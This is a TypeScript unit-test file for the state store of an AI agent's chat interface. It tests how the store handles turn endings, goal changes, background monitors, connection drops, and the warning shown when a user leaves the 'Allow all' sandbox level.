    expect(useStore.getState().taskInfo).toMatchObject({ model: "claude-x", provider: "anthropic", folder: "~" });
    useStore.setState(useStore.getInitialState(), true);
    apply({ type: "model_switched", model: "b", provider: "anthropic" });
    expect(useStore.getState().taskInfo).toBeNull();
  });
});

describe("a skipped repeat and the turn summary's owner", () => {
  it("duplicate_skipped with no turn running sets the fixed error code; the next prompt clears it", () => {
    const s = useStore.getState();
    s.setConnection("open");
    s.addUser("yes");
    useStore.getState().apply({ type: "turn_ended", stop_reason: "duplicate_skipped" });
    expect(useStore.getState().error).toBe("duplicate_skipped");
    expect(useStore.getState().running).toBe(false);
    useStore.getState().addUser("yes, please");
    expect(useStore.getState().error).toBeNull();
  });

  it("a turn that ends is owned by the latest reply, and a later message does not move it", () => {
    const s = useStore.getState();
    s.setConnection("open");
    s.addUser("q");
    useStore.getState().apply({ type: "turn_started" });
    useStore.getState().apply({ type: "tool_started", id: "a", name: "bash" });
    useStore.getState().apply({ type: "text", text: "a" });
    useStore.getState().apply({ type: "turn_ended", stop_reason: "done" });
    const owner = useStore.getState().messages.find((m) => m.role === "assistant")!.id;
    expect(useStore.getState().turnOwner).toBe(owner);
    useStore.getState().addUser("refused");
    expect(useStore.getState().turnOwner).toBe(owner);
    useStore.getState().apply({ type: "turn_started" });
    expect(useStore.getState().turnOwner).toBeNull();
  });

  it("a background helper becomes background only on a clean end the person did not stop", () => {
    const run = (stop: boolean, reason: string) => {
      useStore.setState(useStore.getInitialState(), true);
      const s = useStore.getState();
      s.setConnection("open");
      s.apply({ type: "turn_started" });
      s.apply({ type: "helper_started", helper: 0, kind: "explore", model: null, background: true });
      s.apply({ type: "helper_started", helper: 1, kind: "explore", model: null });
      if (stop) useStore.getState().noteStop();
      useStore.getState().apply({ type: "turn_ended", stop_reason: reason });
      return useStore.getState().helpers.map((h) => h.status);
    };
    expect(run(false, "done")).toEqual(["background", "stopped"]);
    expect(run(true, "done")).toEqual(["stopped", "stopped"]);
    expect(run(false, "interrupted")).toEqual(["stopped", "stopped"]);
    // A failed turn is never a clean end, even when its stop reason says done.
    useStore.setState(useStore.getInitialState(), true);
    const f = useStore.getState();
    f.setConnection("open");
    f.apply({ type: "turn_started" });
    f.apply({ type: "helper_started", helper: 0, kind: "explore", model: null, background: true });
    f.apply({ type: "turn_failed", reason: "unknown" });
    f.apply({ type: "turn_ended", stop_reason: "done" });
    expect(useStore.getState().helpers.map((h) => h.status)).toEqual(["stopped"]);
  });
});

describe("goal state and changes", () => {
  const info = (extra: object = {}) => parseEvent(JSON.stringify({ type: "task_info", folder: "~/w", sandbox: "workspace-write", model: "m1", provider: "openai", ...extra }))!;

  it("takes the goal from the goal event and from task_info, absent meaning not supported", () => {
    const s = useStore.getState();
    s.setConnection("open");
    useStore.getState().apply(info({}));
    expect(useStore.getState().goal).toBeNull();
    useStore.getState().apply({ type: "goal", state: "set", text: "Sort photos", saved: false });
    expect(useStore.getState().goal).toEqual({ state: "set", text: "Sort photos", saved: false });
    useStore.getState().apply({ type: "goal", state: "none" });
    expect(useStore.getState().goal).toEqual({ state: "none" });
    useStore.getState().apply(info({ goal: { state: "set", text: "Ship it", saved: true }, goal_request: "r1", goal_result: { request: "r0", code: "refused" } }));
    expect(useStore.getState().goal).toEqual({ state: "set", text: "Ship it", saved: true });
    expect(useStore.getState().goalRequest).toBe("r1");
    expect(useStore.getState().goalResult).toEqual({ request: "r0", code: "refused" });
    // A replacement child or an older child without a goal clears what was known.
    useStore.getState().apply(info({}));
    expect(useStore.getState().goal).toBeNull();
  });

  it("settles one change by request and clears the local and snapshot requests", () => {
    const s = useStore.getState();
    s.setConnection("open");
    useStore.getState().noteGoal("r1");
    expect(useStore.getState().goalSent).toBe("r1");
    useStore.getState().apply({ type: "goal_result", request: "r1", code: "done" });
    expect(useStore.getState().goalSent).toBeNull();
    expect(useStore.getState().goalResult).toEqual({ request: "r1", code: "done" });
    useStore.getState().apply(info({ goal_request: "r2" }));
    expect(useStore.getState().goalRequest).toBe("r2");
    useStore.getState().apply({ type: "goal_result", request: "r2", code: "busy" });
    expect(useStore.getState().goalRequest).toBeNull();
    expect(useStore.getState().goalResult).toEqual({ request: "r2", code: "busy" });
  });

  it("learns an unknown end after a reconnect or events lost, not after a good snapshot result", () => {
    const s = useStore.getState();
    s.setConnection("open");
    useStore.getState().noteGoal("r1");
    useStore.getState().setConnection("closed");
    useStore.getState().setConnection("open");
    useStore.getState().apply(info({}));
    expect(useStore.getState().goalResult).toEqual({ request: "r1", code: "unknown" });
    expect(useStore.getState().goalSent).toBeNull();

    useStore.getState().noteGoal("r2");
    useStore.getState().setConnection("closed");
    useStore.getState().setConnection("open");
    useStore.getState().apply(info({ goal_result: { request: "r2", code: "done" } }));
    expect(useStore.getState().goalResult).toEqual({ request: "r2", code: "done" });
    expect(useStore.getState().goalSent).toBeNull();
  });

  it("settles an outstanding change as unknown when the agent stops, and clears on terminal", () => {
    const s = useStore.getState();
    s.setConnection("open");
    useStore.getState().noteGoal("r1");
    useStore.getState().apply({ type: "agent_stopped", reason: "chela_ended" });
    expect(useStore.getState().goalSent).toBeNull();
    expect(useStore.getState().goalNotChanged).toBe(true);
    expect(useStore.getState().goalResult).toEqual({ request: "r1", code: "unknown" });
    useStore.getState().apply(info({ goal_request: "r2" }));
    useStore.getState().setConnection("terminal");
    expect(useStore.getState().goalRequest).toBeNull();
    expect(useStore.getState().goalResult).toBeNull();
  });

  it("does not take a live snapshot without the request as its answer, but does after events were lost", () => {
    const s = useStore.getState();
    s.setConnection("open");
    useStore.getState().apply(info({}));
    useStore.getState().noteGoal("r1");
    useStore.getState().apply(info({}));
    expect(useStore.getState().goalSent).toBe("r1");
    expect(useStore.getState().goalResult).toBeNull();
    useStore.getState().apply({ type: "error", code: "events_lost" });
    useStore.getState().apply(info({}));
    expect(useStore.getState().goalSent).toBeNull();
    expect(useStore.getState().goalResult).toEqual({ request: "r1", code: "unknown" });
  });

  it("does not call another window's failed change this window's", () => {
    useStore.getState().setConnection("open");
    useStore.getState().noteGoal("r1");
    useStore.getState().apply({ type: "goal_result", request: "another", code: "failed" });
    expect(useStore.getState().goalNotChanged).toBe(false);
    expect(useStore.getState().goalSent).toBe("r1");
  });

  it("keeps an after-close failure until the dialog opens or a later change is done", () => {
    const s = useStore.getState();
    s.setConnection("open");
    useStore.getState().noteGoalDialog(true);
    useStore.getState().noteGoal("r1");
    useStore.getState().apply({ type: "goal_result", request: "r1", code: "refused" });
    expect(useStore.getState().goalNotChanged).toBe(false);
    useStore.getState().noteGoalDialog(false);
    useStore.getState().noteGoal("r2");
    useStore.getState().apply({ type: "goal_result", request: "r2", code: "unknown" });
    expect(useStore.getState().goalNotChanged).toBe(true);
    useStore.getState().noteGoalDialog(true);
    expect(useStore.getState().goalNotChanged).toBe(false);
    useStore.getState().noteGoalDialog(false);
    useStore.getState().noteGoal("r3");
    useStore.getState().apply({ type: "goal_result", request: "r3", code: "failed" });
    expect(useStore.getState().goalNotChanged).toBe(true);
    useStore.getState().apply({ type: "goal_result", request: "later", code: "done" });
    expect(useStore.getState().goalNotChanged).toBe(false);
  });
});

describe("background state and stops", () => {
  const info = (extra: object = {}) => parseEvent(JSON.stringify({ type: "task_info", folder: "~/w", sandbox: "workspace-write", model: "m1", provider: "openai", ...extra }))!;
  const monitor = { kind: "monitor", id: "m1", label: "Watch files", started_ms: 1000, target: "monitor:session:m1:1" } as const;
  const agent = { kind: "agent", id: "call-1", label: "Explore", started_ms: 500 } as const;

  it("keeps the snapshot from the event and task_info, and remembers that a monitor was seen", () => {
    useStore.getState().setConnection("open");
    useStore.getState().apply({ type: "background", state: "ok", items: [agent], queued: 1, omitted: 0 });
    expect(useStore.getState().background).toEqual({ state: "ok", items: [agent], queued: 1, omitted: 0 });
    expect(useStore.getState().backgroundSeen).toBe(false, "an agent item is not a monitor");

    useStore.getState().apply({ type: "background", state: "ok", items: [monitor], queued: 0, omitted: 2 });
    expect(useStore.getState().background?.items).toEqual([monitor]);
    expect(useStore.getState().backgroundSeen).toBe(true);
    // The list empty again: the card stays.
    useStore.getState().apply({ type: "background", state: "ok", items: [], queued: 0, omitted: 0 });
    expect(useStore.getState().background).toEqual({ state: "ok", items: [], queued: 0, omitted: 0 });
    expect(useStore.getState().backgroundSeen).toBe(true);

    // task_info carries the same object; absent (old child or not known yet) clears it but keeps the card.
    const fromInfo = { state: "ok", items: [monitor], queued: 0, omitted: 0 };
    useStore.getState().apply(info({ background: fromInfo }));
    expect(useStore.getState().background).toEqual(fromInfo);
    useStore.getState().apply(info({}));
    expect(useStore.getState().background).toBeNull();
    expect(useStore.getState().backgroundSeen).toBe(true);
  });

  it("clears the card and any stop on a stop or a terminal connection", () => {
    useStore.getState().setConnection("open");
    useStore.getState().apply({ type: "background", state: "ok", items: [monitor], queued: 0, omitted: 0 });
    useStore.getState().noteBackgroundStop("r1", monitor.target, monitor.label);
    useStore.getState().apply({ type: "agent_stopped", reason: "chela_ended" });
    expect(useStore.getState().background).toBeNull();
    expect(useStore.getState().backgroundSeen).toBe(false);
    expect(useStore.getState().backgroundStop).toBeNull();

    useStore.getState().apply({ type: "background", state: "ok", items: [monitor], queued: 0, omitted: 0 });
    useStore.getState().noteBackgroundStop("r2", monitor.target, monitor.label);
    useStore.getState().setConnection("terminal");
    expect(useStore.getState().background).toBeNull();
    expect(useStore.getState().backgroundSeen).toBe(false);
    expect(useStore.getState().backgroundStop).toBeNull();
  });

  it("tracks the last stop by request, replaces it on the next stop, and marks the item stopping", () => {
    useStore.getState().setConnection("open");
    useStore.getState().apply({ type: "background", state: "ok", items: [monitor], queued: 0, omitted: 0 });
    useStore.getState().noteBackgroundStop("r1", monitor.target, monitor.label);
    expect(useStore.getState().backgroundStop).toEqual({ request: "r1", target: monitor.target, label: monitor.label, code: null });
    // Another request does not settle this one.
    useStore.getState().apply({ type: "background_stop", request: "other", target: monitor.target, code: "not_found" });
    expect(useStore.getState().backgroundStop?.code).toBeNull();
    useStore.getState().apply({ type: "background_stop", request: "r1", target: monitor.target, code: "stopping" });
    expect(useStore.getState().backgroundStop?.code).toBe("stopping");
    expect(useStore.getState().background?.items[0]?.stopping).toBe(true);

    useStore.getState().noteBackgroundStop("r2", monitor.target, monitor.label);
    expect(useStore.getState().backgroundStop).toEqual({ request: "r2", target: monitor.target, label: monitor.label, code: null });
    useStore.getState().apply({ type: "background_stop", request: "r2", target: monitor.target, code: "unknown" });
    expect(useStore.getState().backgroundStop?.code).toBe("unknown");
  });

  it("a background event or result after the task stopped is ignored", () => {
    useStore.getState().setConnection("open");
    useStore.getState().apply({ type: "agent_stopped", reason: "chela_ended" });
    useStore.getState().apply({ type: "background", state: "ok", items: [monitor], queued: 0, omitted: 0 });
    useStore.getState().apply({ type: "background_stop", request: "r1", target: monitor.target, code: "stopping" });
    expect(useStore.getState().background).toBeNull();
    expect(useStore.getState().backgroundStop).toBeNull();
  });

  it("lost events let go of a stop that still waits, and keep one that was answered", () => {
    const lost = () => useStore.getState().apply({ type: "error", code: "events_lost" });
    useStore.getState().apply({ type: "background", state: "ok", items: [monitor], queued: 0, omitted: 0 });
    useStore.getState().noteBackgroundStop("r1", monitor.target, monitor.label);
    lost();
    expect(useStore.getState().backgroundStop).toBeNull();
    useStore.getState().noteBackgroundStop("r2", monitor.target, monitor.label);
    useStore.getState().apply({ type: "background_stop", request: "r2", target: monitor.target, code: "stopping" });
    lost();
    expect(useStore.getState().backgroundStop?.code).toBe("stopping");
  });

  it("a dropped connection clears the rows and stop but keeps the seen card; terminal clears it", () => {
    for (const connection of ["closed", "connecting", "failed", "open"] as const) {
      useStore.getState().setConnection("open");
      useStore.getState().apply({ type: "background", state: "ok", items: [monitor], queued: 0, omitted: 0 });
      useStore.getState().noteBackgroundStop("r1", monitor.target, monitor.label);
      useStore.getState().setConnection(connection);
      expect(useStore.getState().background, connection).toBeNull();
      expect(useStore.getState().backgroundStop, connection).toBeNull();
      expect(useStore.getState().backgroundSeen, connection).toBe(true);
    }
    // task_info brings the list back after a drop.
    useStore.getState().setConnection("closed");
    useStore.getState().setConnection("open");
    const fromInfo = { state: "ok", items: [monitor], queued: 0, omitted: 0 };
    useStore.getState().apply(info({ background: fromInfo }));
    expect(useStore.getState().background).toEqual(fromInfo);
    expect(useStore.getState().backgroundSeen).toBe(true);
    // Terminal clears the list and the seen card.
    useStore.getState().setConnection("terminal");
    expect(useStore.getState().background).toBeNull();
    expect(useStore.getState().backgroundStop).toBeNull();
    expect(useStore.getState().backgroundSeen).toBe(false);
  });
});

describe("Allow all warning and the model after a failed retry", () => {
  const EDIT = { sandbox: "workspace-write", ask: false } as const;
  const ALL = { sandbox: "allow-all", ask: false } as const;
  const info = (sandbox: "workspace-write" | "allow-all") => ({
    type: "task_info", folder: "~", sandbox, model: "a", provider: "chatgpt", skills: null, connectors: null, confined: false,
  }) as const;

  it("leaving Allow all warns only when a command ran since it was chosen in this page, and keeps showing when the page cannot know", () => {
    const loaded = createTaskStore();
    loaded.getState().apply(info("allow-all"));
    loaded.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
    expect(loaded.getState().safetyNotes.at(-1)?.leftAllowAll).toBe(true);

    const at = (level: typeof EDIT | typeof ALL) => ({ type: "safety", changeable: true, level, pending: null, changing: null, failed: null, on_command: false, command_left: false, ask_before: false, heard: false }) as never;
    const chosen = createTaskStore();
    chosen.getState().apply(info("workspace-write"));
    chosen.getState().apply(at(EDIT));
    chosen.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: false, level: ALL });
    chosen.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
    expect(chosen.getState().safetyNotes.at(-1)?.leftAllowAll).toBe(false);

    // Work in the background that only the next task_info tells of (its own event was lost) counts as well.
    const told = (items: object[], omitted = 0) => {
      const s = createTaskStore();
      s.getState().apply(info("workspace-write"));
      s.getState().apply(at(EDIT));
      s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: false, level: ALL });
      s.getState().apply({ ...info("allow-all"), background: { state: "ok", items, queued: 0, omitted } } as never);
      s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
      return s.getState().safetyNotes.at(-1)?.leftAllowAll;
    };
    expect(told([{ kind: "agent", id: "c", label: "Explore", started_ms: 1 }])).toBe(true);
    expect(told([], 1)).toBe(true);
    expect(told([])).toBe(false);
    // Outside Allow all it is no reason to warn later.
    const edits = createTaskStore();
    edits.getState().apply({ ...info("workspace-write"), background: { state: "ok", items: [], queued: 0, omitted: 1 } } as never);
    expect(edits.getState().allowAllCommand).toBe(false);

    const warned = (tool: object, between?: (s: ReturnType<typeof createTaskStore>) => void) => {
      const ran = createTaskStore();
      ran.getState().apply(info("workspace-write"));
      ran.getState().apply(at(EDIT));
      between?.(ran);
      ran.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: false, level: ALL });
      ran.getState().apply({ type: "turn_started" });
      ran.getState().apply({ type: "tool_started", id: "c1", ...tool } as never);
      ran.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
      return ran.getState().safetyNotes.at(-1)?.leftAllowAll;
    };
    expect(warned({ name: "bash", detail: { kind: "command", subject: "echo" } })).toBe(true);
    // A helper, a connector or an unknown tool may have run a command of its own.
    expect(warned({ name: "agent", detail: { kind: "agent" } })).toBe(true);
    expect(warned({ name: "something" })).toBe(true);
    expect(warned({ name: "read", detail: { kind: "read", subject: "a.txt" } })).toBe(false);
    expect(warned({ name: "edit", detail: { kind: "edit", subject: "a.txt" } })).toBe(false);
    // Changed while the page was away: it cannot know.
    expect(warned({ name: "read", detail: { kind: "read", subject: "a.txt" } }, (s) => s.getState().setConnection("connecting"))).toBe(true);
  });

  const tellAll = (s: ReturnType<typeof createTaskStore>) =>
    s.getState().apply({ type: "safety", changeable: true, level: ALL, pending: null, changing: null, failed: null, on_command: false, command_left: false, ask_before: false, heard: false } as never);

  it.each([
    ["an unreadable frame", (s: ReturnType<typeof createTaskStore>) => s.getState().drop("unreadable"), true],
    ["a helper that goes on", (s: ReturnType<typeof createTaskStore>) => s.getState().apply({ type: "helper_progress", helper: 1, tools: 2, last: "read", elapsed_secs: null }), true],
    ["work in the background", (s: ReturnType<typeof createTaskStore>) => s.getState().apply({ type: "background", state: "ready", items: [{ kind: "command", id: "b1", label: "sleep", started_ms: 1 }], queued: 0, omitted: 0 } as never), true],
    ["an empty background list", (s: ReturnType<typeof createTaskStore>) => s.getState().apply({ type: "background", state: "ready", items: [], queued: 0, omitted: 0 } as never), false],
    ["the same level told twice", (s: ReturnType<typeof createTaskStore>) => { tellAll(s); tellAll(s); }, false],
    ["a helper, then the same level told twice", (s: ReturnType<typeof createTaskStore>) => {
      tellAll(s);
      s.getState().apply({ type: "helper_progress", helper: 1, tools: 2, last: "read", elapsed_secs: null });
      tellAll(s);
    }, true],
  ] as const)("leaving Allow all after %s: the warning shows = %s", (_what, during, expected) => {
    const s = createTaskStore();
    s.getState().apply(info("workspace-write"));
    s.getState().apply({ type: "safety", changeable: true, level: EDIT, pending: null, changing: null, failed: null, on_command: false, command_left: false, ask_before: false, heard: false } as never);
    s.getState().apply({ type: "turn_started" });
    s.getState().apply({ type: "helper_started", helper: 1, kind: "explore", model: null } as never);
    s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: false, level: ALL });
    during(s);
    s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
    expect(s.getState().safetyNotes.at(-1)?.leftAllowAll).toBe(expected);
  });

  // The Safety state and task_info may both say the new level before the line for the change comes, in either order.
  const say = (s: ReturnType<typeof createTaskStore>, level: typeof EDIT | typeof ALL) =>
    s.getState().apply({ type: "safety", changeable: true, level, pending: null, changing: null, failed: null, on_command: false, command_left: false, ask_before: false, heard: false } as never);
  const safetyFirst = (s: ReturnType<typeof createTaskStore>) => { say(s, EDIT); s.getState().apply(info("workspace-write")); };
  const infoFirst = (s: ReturnType<typeof createTaskStore>) => { s.getState().apply(info("workspace-write")); say(s, EDIT); };
  const roundOfAllowAll = (s: ReturnType<typeof createTaskStore>, told: (s: ReturnType<typeof createTaskStore>) => void, command: boolean) => {
    say(s, ALL);
    s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: false, level: ALL });
    s.getState().apply(info("allow-all"));
    s.getState().apply({ type: "turn_started" });
    if (command) s.getState().apply({ type: "tool_started", id: "c1", name: "bash", detail: { kind: "command", subject: "echo" } } as never);
    s.getState().apply({ type: "turn_ended", stop_reason: "end_turn" });
    told(s);
    s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
    return s.getState().safetyNotes.at(-1)?.leftAllowAll;
  };
  const onEdit = () => {
    const s = createTaskStore();
    s.getState().apply(info("workspace-write"));
    say(s, EDIT);
    return s;
  };

  it.each([["the Safety state first", safetyFirst], ["task_info first", infoFirst], ["both, twice", (s: ReturnType<typeof createTaskStore>) => { safetyFirst(s); infoFirst(s); }]] as const)("leaving Allow all, told by %s: warns only when a command ran", (_what, told) => {
    expect(roundOfAllowAll(onEdit(), told, false)).toBe(false);
    expect(roundOfAllowAll(onEdit(), told, true)).toBe(true);
    // Each round counts for itself.
    const twice = onEdit();
    expect(roundOfAllowAll(twice, told, true)).toBe(true);
    expect(roundOfAllowAll(twice, told, false)).toBe(false);
    expect(roundOfAllowAll(twice, told, true)).toBe(true);
  });

  it.each([
    ["an unreadable frame", (s: ReturnType<typeof createTaskStore>) => s.getState().drop("unreadable")],
    ["a new connection", (s: ReturnType<typeof createTaskStore>) => s.getState().setConnection("connecting")],
    ["a closed connection", (s: ReturnType<typeof createTaskStore>) => s.getState().setConnection("closed")],
    ["lost events", (s: ReturnType<typeof createTaskStore>) => s.getState().apply({ type: "error", code: "events_lost" } as never)],
  ] as const)("what was known of Allow all is not used after %s", (_what, lost) => {
    expect(roundOfAllowAll(onEdit(), (s) => { safetyFirst(s); lost(s); }, false)).toBe(true);
  });

  const bash = { type: "tool_started", id: "late", name: "bash", detail: { kind: "command", subject: "echo" } };
  const work = { state: "ok", items: [{ kind: "agent", id: "c", label: "Explore", started_ms: 1 }], queued: 0, omitted: 0 };
  it.each([
    ["a command", bash],
    ["a helper's work", { type: "helper_progress", helper: 1, tools: 2, last: "read", elapsed_secs: null }],
    ["work in the background", { type: "background", ...work }],
    ["a task_info with work in the background", { ...info("workspace-write"), background: work }],
  ] as const)("%s told after the new level still brings the warning", (_what, late) => {
    expect(roundOfAllowAll(onEdit(), (s) => {
      s.getState().apply({ type: "turn_started" });
      s.getState().apply({ type: "helper_started", helper: 1, kind: "explore", model: null } as never);
      safetyFirst(s);
      s.getState().apply(late as never);
    }, false)).toBe(true);
  });

  it("work in the background told by the task_info that ends Allow all brings the warning", () => {
    expect(roundOfAllowAll(onEdit(), (s) => { say(s, EDIT); s.getState().apply({ ...info("workspace-write"), background: work } as never); }, false)).toBe(true);
  });

  it("Allow all chosen again before the line for leaving it: the command of the first time still counts", () => {
    const again = (s: ReturnType<typeof createTaskStore>) => { safetyFirst(s); s.getState().apply(info("allow-all")); say(s, ALL); };
    expect(roundOfAllowAll(onEdit(), again, true)).toBe(true);
    expect(roundOfAllowAll(onEdit(), again, false)).toBe(false);
    // Left a second time as well, and still no line.
    expect(roundOfAllowAll(onEdit(), (s) => { again(s); safetyFirst(s); }, true)).toBe(true);
    expect(roundOfAllowAll(onEdit(), (s) => { again(s); safetyFirst(s); }, false)).toBe(false);
  });

  it("Allow all left twice before a line came, the first time not watched from its start: warns", () => {
    expect(roundOfAllowAll(onEdit(), (s) => { s.getState().drop("unreadable"); safetyFirst(s); s.getState().apply(info("allow-all")); say(s, ALL); safetyFirst(s); }, false)).toBe(true);
  });

  const helperStarts = (s: ReturnType<typeof createTaskStore>) => s.getState().apply({ type: "helper_started", helper: 1, kind: "explore", model: null } as never);
  const helperEnds = (s: ReturnType<typeof createTaskStore>) => s.getState().apply({ type: "helper_ended", helper: 1, status: "completed", duration_secs: 1 } as never);
  it("a helper that starts under Allow all counts, also with nothing told of its work", () => {
    expect(roundOfAllowAll(onEdit(), (s) => { s.getState().apply({ type: "turn_started" }); helperStarts(s); safetyFirst(s); }, false)).toBe(true);
  });

  it("a helper from before Allow all that ends under it counts", () => {
    const s = onEdit();
    s.getState().apply({ type: "turn_started" });
    helperStarts(s);
    say(s, ALL);
    s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: false, level: ALL });
    helperEnds(s);
    safetyFirst(s);
    s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
    expect(s.getState().safetyNotes.at(-1)?.leftAllowAll).toBe(true);
  });

  it("the line for leaving Allow all before both states: each later round still counts for itself", () => {
    const s = onEdit();
    for (const command of [false, true, false]) {
      expect(roundOfAllowAll(s, () => {}, command)).toBe(command);
      infoFirst(s);
    }
  });

  it("the line for a change uses up what was known of Allow all", () => {
    const s = onEdit();
    roundOfAllowAll(s, safetyFirst, false);
    expect(s.getState().allowAllLeft).toBeNull();
    s.getState().apply({ type: "safety_changed", may_run: false, left_allow_all: true, level: EDIT });
    expect(s.getState().safetyNotes.at(-1)?.leftAllowAll).toBe(true);
  });

  it("keeps the model change open after a failed retry, so Go back is offered again", () => {
    const s = createTaskStore();
    s.getState().setConnection("open");
    s.getState().apply(info("workspace-write"));
    s.getState().apply({ type: "model_switched", model: "b", provider: "chatgpt" });
    const fail = () => {
      s.getState().apply({ type: "turn_started" });
      s.getState().apply({ type: "turn_failed", reason: "model_unavailable" });
      s.getState().apply({ type: "turn_ended", stop_reason: "error" });
    };
    fail();
    expect(s.getState().unanswered).toEqual({ from: "a", to: "b" });
    // Try again sends a message, then that reply fails too.
    s.getState().addUser("hello");
    expect(s.getState().unanswered).toBeNull();
    fail();
    expect(s.getState().unanswered).toEqual({ from: "a", to: "b" });
  });
});
